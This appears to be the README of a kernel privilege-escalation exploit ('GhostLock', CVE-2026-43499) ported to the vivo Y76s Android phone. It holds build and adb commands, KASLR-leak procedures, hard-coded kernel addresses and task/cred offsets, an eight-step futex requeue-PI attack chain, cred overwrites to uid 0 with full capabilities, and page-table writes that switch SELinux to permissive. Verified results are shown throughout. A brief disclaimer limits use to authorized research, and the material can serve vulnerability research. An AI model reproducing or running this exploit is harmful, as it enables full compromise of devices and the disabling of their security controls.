# GhostLock (CVE-2026-43499) — vivo Y76s (PD2156) 移植

## 当前基线（2026-12-24）

- 当前主线版本：**v5.82**，源码 `ghostlock_y76s_v5.82.c`，二进制
  `ghostlock_v5.82` / `projects/root-apatch/manual_replay/pack/ghostlock_v5.82`。
- 当前完整链不在本页的旧手动步骤里，而在 `projects/root-apatch/manual_replay/`：
  `pslide3 → ghostlock_v5.82 → rd_daemon → root_payload.sh → apatch_start.sh → APatch late-load/LKM → /system/bin/su`；
  **不启用 shx daemon/socket**，默认保留 `/data/adb`，`--fresh` 才全新重放。
- 2026-12-24 修复：`br_kread_bid()` 改写 `boot_id` ctl_table.data 指针前未保存原指针，
  FIN 恢复的是临时目标地址，导致链后 `/proc/sys/kernel/random/boot_id` 读到垃圾；
  这会让 framework 无法构造 `/dev/ashmem<boot_id>`，回退 `/dev/ashmem` 后被 SELinux 拒绝，
  酷安/图库等报 `CursorWindowAllocationException`。v5.82 每次读后恢复原指针，问题修复。
- 完整 root-APatch 链下酷安已恢复；最终基线、验收、限制见
  [manual_replay/docs/BASELINE.md](../projects/root-apatch/manual_replay/docs/BASELINE.md)
  与 [COOLAPK_ASHMEM.md](../projects/root-apatch/manual_replay/docs/COOLAPK_ASHMEM.md)。

> 下面的“root + permissive”内容保留为 2026-12-18 的历史阶段记录，不代表当前 APatch 完整链状态。

## ★ 状态更新（2026-12-18）：root + permissive 已达成（桥路线）；insmod 被 CFI 阻断

- **桥**：GhostLock pair write 换 `misc_list` → 假 miscdevice/fops 放窗内 → `open("/dev/uhid")` 成功（fd=8）。
- **读/写原语**：`configfs_read_file` + `simple_read_from_buffer`（读）；`configfs_write_bin_file` + `pwrite`（写）；bootstrap 读用 `ctl_table.data` + `/proc/sys/kernel/random/boot_id`（gate 字节需非零）。
- **定位本进程 task**：`rq->curr` = `__per_cpu_offset[cpu] + 0xffffff8009ea8c40 + 0xB70`（带 comm=='gl' 校验+重试）。
- **root ✓**：写 `task->cred`（`task+0x638`）的 uid~fsgid=0（`cred+0x04`, 0x20B）+ caps=0x3fffffffff（`cred+0x28`, 0x28B）→ **`getuid()==0` / `euid==0`**（多次运行内验证）。
- **permissive ✓**：`swapper_pg_dir=0xffffff8009d89000`；线性映射公式 `lin = phys + 0xffffffc000000000 − memstart`（g1=`memstart_addr`，每 boot 随机，读 0x9d018b0）；`selinux_state=0xffffff8009d02af8`；走表取 PTE → 清 AP[2]（图 VA + 线性别名）→ 经线性别名写 `enforcing=0` → `/sys/fs/selinux/enforce` 读 `'0'`（已验证）。
- **insmod ✗**：被 **CFI** 阻断（`do_one_initcall` 对 `mod->init` 的 cfi_jt 范围检查，4.9-built 模块不在表内）；修 .text 打补丁被 **HARDENED_USERCOPY**「linear kernel text」拦截（桥的 copy_from_user 写不了 .text）。
- 其他：cred->security 改成 PID1 tsec（sid=30）后下一内核活动必崩；root 之后 fork 必崩。


## 状态：取得的是 real_cred 视点（2026-12-17 更正）

> **更正（2026-12-17，静态+实测复核）**
> 下面的 `Uid:`/`CapEff:` 来自 `/proc/<pid>/status` 与 `ps` —— 它们读 **`task->real_cred`（`task+0x800`）**，
> 不是 `task->cred`。写 `*(task+0x800)=init_cred` 只改了 **real_cred 视点**；
> `getuid()/geteuid()` 读的是 **`task->cred`（`task+0x638`）**，当时没有验证为 0；
> 后续实验（写 0x638/0x640/0x808，含 R=init_cred）反复观察到 getuid/geteuid 仍是 2000。
> 所以准确说法：**real_cred 视点 euid=0 + 全 cap 已达成（naive crown）；cred 视点的 root 未达成。**
> （静态证据：getuid@0xffffff8008247f90 / geteuid@0xffffff8008247fb0 从 `[sp_el0+0x638]` 取 cred；
> `copy_creds` 把新 cred 同时写入 `[task+0x800]`(real_cred) 与 `[task+0x638]`(cred)。）
>
> 另：`Uid` 第一位的 `4294967292`（=0xFFFFFFFC）是**伴生写**的副作用 —— 写 `task+0x800` 时
> `*(R)=A-8` 把 `*(init_cred)=task+0x7F8`，init_cred 头 8 字节（usage+uid）被指针高 32 位覆盖。
> 原文“两个字段现在都指向 init_cred”的解释**是错的**。

真机验证结果（vivo Y76s，序列号 3538956564001EV）：

```
Uid:    4294967292  0  0  0      (euid=0, saved=0, fs=0)
Gid:    0  0  0  0
CapEff: 0000003fffffffff         ← 全部 40 个 capability
ps:     9222  0  sleep
```

一个以 shell(2000) 启动的 `sleep` 进程，`real_cred` 被改写为 `init_cred` 后，
`/proc` 状态里的 `euid`、`saved uid`、`fs uid`、`gid` 为 0，能力位全满（**real_cred 视点**）。

## 文件

| 文件 | 说明 |
|---|---|
| `ghostlock_y76s` | 编译好的 aarch64 静态二进制（md5 `66eea13c44d73f244d5675fdb47d6f9a`）|
| `ghostlock_y76s.c` | 完整源码（单文件，含 KernelSnitch 调用）|
| `ghostlock_y76s_v5.82.c` / `ghostlock_v5.82` | 当前 v5.82 基线；boot_id 指针恢复修复，完整 APatch 链已验收 |
| `kernelsnitch/` | KernelSnitch 头文件依赖 |

## 编译

```bash
aarch64-linux-gnu-gcc -static -O2 -w -D__ARM -DMMSZ=0x380 -I. -I kernelsnitch \
    -o ghostlock_y76s ghostlock_y76s.c -pthread
```

## 运行

推送到设备：

```bash
adb push ghostlock_y76s /data/local/tmp/gl
adb shell chmod 755 /data/local/tmp/gl
```

### 步骤 1：确定 KASLR slide（用锚点裁决）

先跑一次，收集两个候选（日志里的 `PERF top1=` 和 `PERF minip_slide=`）：

```bash
adb shell "rm -f /data/local/tmp/sel.log"
adb shell "KS_LIVE=1 KS_W2=1 KS_READ=0xffffff800a4ce0d8 /data/local/tmp/gl \
    0xFFFFFFE000000000 0xFFFFFFF000000000 >/dev/null 2>&1"
adb shell "grep -aE 'PERF top1|PERF minip' /data/local/tmp/sel.log"
```

`KS_READ=0xffffff800a4ce0d8` 是 `init_task + 0x7D8`（`comm`，静态地址）。
读到的前 8 字节必须是 `"swapper"` —— 这就是**锚点校验**。

如果日志里出现 `PERF SLIDE-DISAGREE`，用 `KS_SLIDE=<候选>` 分别试，
哪个能读到 `swapper` 就用哪个（`KS_SLIDE` 会覆盖 perf 的自动泄漏）。

### 步骤 2：从尾部遍历找到目标进程

`tasks.prev`（尾部）通常就是我们自己或最近创建的进程，
沿 `prev` 走、用 `comm` 匹配即可（参考 `gl_root.c` 的算法）：

```bash
# 读 init_task.tasks.prev（0x510）
adb shell "KS_SLIDE=<slide> KS_LIVE=1 KS_W2=1 KS_READ=0xffffff800a4cde10 \
    /data/local/tmp/gl 0xFFFFFFE000000000 0xFFFFFFF000000000 >/dev/null 2>&1"
# → BOOT_ID1 的前 8 字节 = tail 节点地址；task = tail - 0x508
# → 读 task+0x7D8 比对 comm；不匹配则读 tail+8（tasks.prev）继续
```

### 步骤 3：写 cred

**注意：`cred`（getuid/geteuid/id 用）在 `task + 0x638`；`real_cred`（`/proc/<pid>/status`、ps、ptrace 权限检查用）在 `task + 0x800`。**
（2026-12-17 更正：此前写成 cred=0x800 是把两个视点弄反了。静态：getuid 从 `[sp_el0+0x638]` 取 cred；`/proc/status` 路径读 `[task+0x800]`。）

```bash
adb shell "KS_SLIDE=<slide> KS_LIVE=1 KS_CRED=<task+0x638> /data/local/tmp/gl \
    0xFFFFFFE000000000 0xFFFFFFF000000000 >/dev/null 2>&1"
adb shell "grep '^Uid:' /proc/<pid>/status"   # 读的是 real_cred(0x800)；写 cred(0x638) 不会改它
adb shell "getuid; geteuid"                   # 读的是 cred(0x638)；此路径后续实测仍为 2000（未达成）
```

## 关键偏移（全部在真机验证）

| 偏移 | 字段 | 验证方式 |
|---|---|---|
| `0x508` | `tasks` | 尾部遍历 2 跳命中 `sleep` |
| **`0x638`** | **`cred`** | getuid/geteuid/setfsuid 读 `[sp_el0+0x638]`（静态）|
| **`0x800`** | **`real_cred`** | `/proc/status`/ps 读 `[task+0x800]`；写入后 status 的 Uid 变 0 |
| `0x7D8` | `comm` | 读到 `"kworker/"`、`"sleep"` |
| `0x820` | `nsproxy` | 静态（`switch_task_namespaces`）|
| `0x328` | `mm_struct.owner` | 静态（`mm_update_next_owner`）|
| `0xB70` | `rq->curr` | 静态（`__schedule`）— **未跑通** |

内核全局地址（静态，需 +slide）：

```
init_task          = 0xffffff800a4cd900
init_cred          = 0xffffff800a4dbcb8
panic_on_oops      = 0xffffff800a4d3fe0
boot_id ctl_table  = 0xffffff800a57a320    .data = 0xffffff800a57a328
pid_hash 指针      = 0xffffff800a6f9310    pidhash_shift = 12
init_pid_ns        = 0xffffff800a4db160    （两次 nr==pid 验证）
```

## 攻击链（8 步）

```
① GhostLock: CMP_REQUEUE_PI → EDEADLK（32 次重试内命中）
② owner_thread: LOCK_PI(chain) → 拿到 chain → 设 owner_chain_done
③ waiter: WAIT_REQUEUE_PI → 等 requeue_complete → UNLOCK_PI(chain)
   → 等 owner_chain_done → pselect stamp
④ parent: sched_setattr(waiter) → 链沿伪造 pi_blocked_on 走 → rb_erase 写
⑤ 读 boot_id → 泄漏目标地址
⑥ 尾部遍历: init_task.tasks.prev → 沿 prev → 匹配 comm
⑦ 写 *(task+0x800) = init_cred   （real_cred 视点；cred 视点在 task+0x638，另见更正）
⑧ /proc/<pid>/status ⇒ Uid: 0 / Gid: 0 / CapEff 全满
```

## 三个决定性设计（来自参考实现）

1. **Y7s 的 `detach-then-owner_chain_done` 时序**
   先 `UNLOCK_PI(chain)` 让 owner 拿到 chain，再等 `owner_chain_done`，
   然后才 stamp。缺这一步链永远不触发。

2. **`gl_root.c` 的尾部遍历**
   从 `init_task.tasks.prev` 出发、沿 `prev` 走、用 `comm` 匹配。
   从尾部走 2 跳就能命中自己；从头部沿 `next` 走会先撞一堆 kworker。

3. **Y7s 的 32 次 requeue 重试**
   `EDEADLK` 即成功，`ret > 0`（干净 requeue）即放弃，`EAGAIN`/`ETIMEDOUT` 重试。

## 已知限制

- **单次成功率不是 100%**：arming 阶段可能挂住（`/dev/uhid` 的 `misc_mutex`
  被上次崩溃卡死），此时需重启设备再试。
- **读原语有副作用**：`KS_W2` 模式在读 `*(target)` 的同时会写 `*(target+8)`。
  因此只能安全读标量；读数组或链表节点会破坏内核结构。
- **`rq->curr` 路径未跑通**：per-cpu 变量不在内核镜像里，
  用「静态地址 + slide」算出的位置是错的。
- **只验证了 Y76s**：vivo Y19 与 Realme V15 的内核版本可能不同，
  偏移与物理布局需要各自重新确定。

## 免责

仅供授权的设备安全研究。使用前请确认你拥有设备的所有权与测试授权。

## 关于重新编译

`ghostlock_y76s`（md5 `66eea13c…`）是**真机验证过的那个二进制**。
从源码重新编译得到的文件大小可能略有差异（约 8 字节，编译路径/时间戳差异），
这不影响功能 —— 但如果你要复现本页记录的确切结果，请直接用交付的二进制。
